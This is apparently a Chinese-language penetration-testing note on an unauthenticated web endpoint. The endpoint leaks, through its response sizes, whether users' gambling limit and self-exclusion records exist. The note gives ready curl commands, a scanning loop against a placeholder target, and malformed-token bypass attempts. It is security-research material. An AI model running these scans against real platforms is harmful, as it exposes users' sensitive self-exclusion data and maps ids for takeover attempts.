# limits/confirm 免鉴权三态枚举 oracle

## 一句话
匿名 `POST /api/v2/user/limits/confirm/{limitId}/{limitToken}`，用**响应字节数 + message** 区分三种状态，即可零凭据枚举平台实时 limit 记录 id 集合及其状态分布。

## 前置条件
- 目标部署了该端点；前端 bundle 中以 `customerNoAuth` 客户端注册（设计上匿名可达，邮件 limit 确认链路）。
- 无需 Cookie / Authorization / CSRF token。
- 必须能直连目标：本机或环境有 HTTP(S)_PROXY 时会污染结论，curl 一律带 `--noproxy '*'`。

## 三态判据（核心：不要用 HTTP 状态码判断）
| 观测 | 语义 |
|---|---|
| HTTP **500**，body **112B**，`Action can't be confirmed now.` | id ∈ 实时 limit 记录集合，当前状态不可确认 |
| HTTP **500**，body **162B**，`Wrong confirmation token, the request may have expired.` | id ∈ 集合，token 不匹配 ⇒ 记录存在 |
| HTTP **200**，body **60B**，`{"status":"fail","code":404,"message":"Not found","data":{}}` | id ∉ 集合 |
| HTTP 404，body **66B** | 路由不匹配（路径缺段/空段/非数字 id）——不属 oracle 分支，勿计入 |

陷阱：真的「存在」分支返回 **500**，真的「不存在」分支返回 **200**。只看 HTTP 状态码会把结论完全颠倒。

## 命令
```bash
# 0) 单点校准（先确认三态都在）
curl -sk --noproxy '*' -X POST 'https://<TARGET>/api/v2/user/limits/confirm/0/zzProbeTok999' \
  -H 'Content-Type: application/json' -d '' -w '\n[%{http_code} %{size_download}B]\n'
# 期望：body {"status":"fail","code":404,...}  [200 60B]

curl -sk --noproxy '*' -X POST 'https://<TARGET>/api/v2/user/limits/confirm/1/zzProbeTok999' \
  -H 'Content-Type: application/json' -d '' -w '\n[%{http_code} %{size_download}B]\n'
# 期望：Action can't be confirmed now.  [500 112B]

# 1) 全量扫描（1s 间隔；建议扫两轮以上做稳定性比对）
for i in $(seq 1 200); do
  r=$(curl -sk --noproxy '*' -X POST "https://<TARGET>/api/v2/user/limits/confirm/$i/zzProbeTok999" \
      -H 'Content-Type: application/json' -d '' -w '|%{http_code}|%{size_download}')
  echo "$i => $r"; sleep 1
done
```
结果按「字节数」聚合即可：112=in-set-unconfirmable，162=in-set-token-mismatch，60=not-found，其余单独看。

## token 是否可绕（复现时应顺手做，避免误升级结论）
对落在 162B 态的 id，换 12 种畸形 token 各打一次：
`tokAAA111 / tokBBB222 / xyz / 0 / 1 / null / NULL / true / %20 / -1 / undefined / 0e0 / a / 32×0`。
本环境全部恒 162B（112B 态 id 上则恒 112B）⇒ token 比较无弱类型/空值绕过，本条止步于信息泄露。

## 判据成立 / 关闭
- **成立**：三态同时可观测；换 id 时状态按预期翻转；换 token 不改变 in-set 两态的归属；匿名与认证态响应逐字节同构。
- **证伪（立即关闭）**：随机 token 恒定同一 message（退化为二分）；全 id 恒 404；响应随会话/凭据变化。
- **量级参考**：135 个 id 扫描得 125 / 5 / 5 分布，in-set 即为 id 1..130。

## 稳定性与动态性判读
- 同日 3 轮同区间复测逐 id 同态 ⇒ 判定稳定。
- 跨日 id 归属变化是**正常的真实迁移**（记录被确认/新增/清理），不是 oracle 不稳定：本环境 11-07 的 162B 集合含 id=110，11-08 已迁移为 {118,126,127,129,130}。把两次快照都留档，用作「追踪实时记录」的正面证据。
- 若所有 id 长期完全同态且与历史快照零差异，才怀疑命中静态兜底页。

## 失败常见原因
- **全 404 / 66B**：路径写错。必须两段 `/confirm/<id>/<token>`；id 必须为十进制数字；末尾多斜杠、空段、负数都会落到 66B 路由 404。
- **全 401/403**：端点被挂到需认证的客户端，或网关层新增鉴权，匿名面已关。
- **全 500 同一 message**：token 校验被前置，三态塌缩成两态，方向关闭。
- **结果抖动**：经代理 / 被 WAF 改写 body；用 `--noproxy '*'` 单发 `-w '%{size_download}'` 校准。
- **被限流**：1s/请求足够；出现 429 就退避并改多轮慢跑。

## 影响
- 直接：外部可枚举平台真实 limit 记录 id 空间与状态分布。用户自主限制（自我排除/限额）记录的存在性属于敏感合规信息。
- 延伸：为跨用户 limit 确认接管提供精确 id 地图；本环境 token 弱比较全阴，接管未打通。
- 链路位置：本 oracle 本身不出钱，属资金/风控链路周边验证面，分级 low；先拿 id 地图再决定是否投入 token 猜测。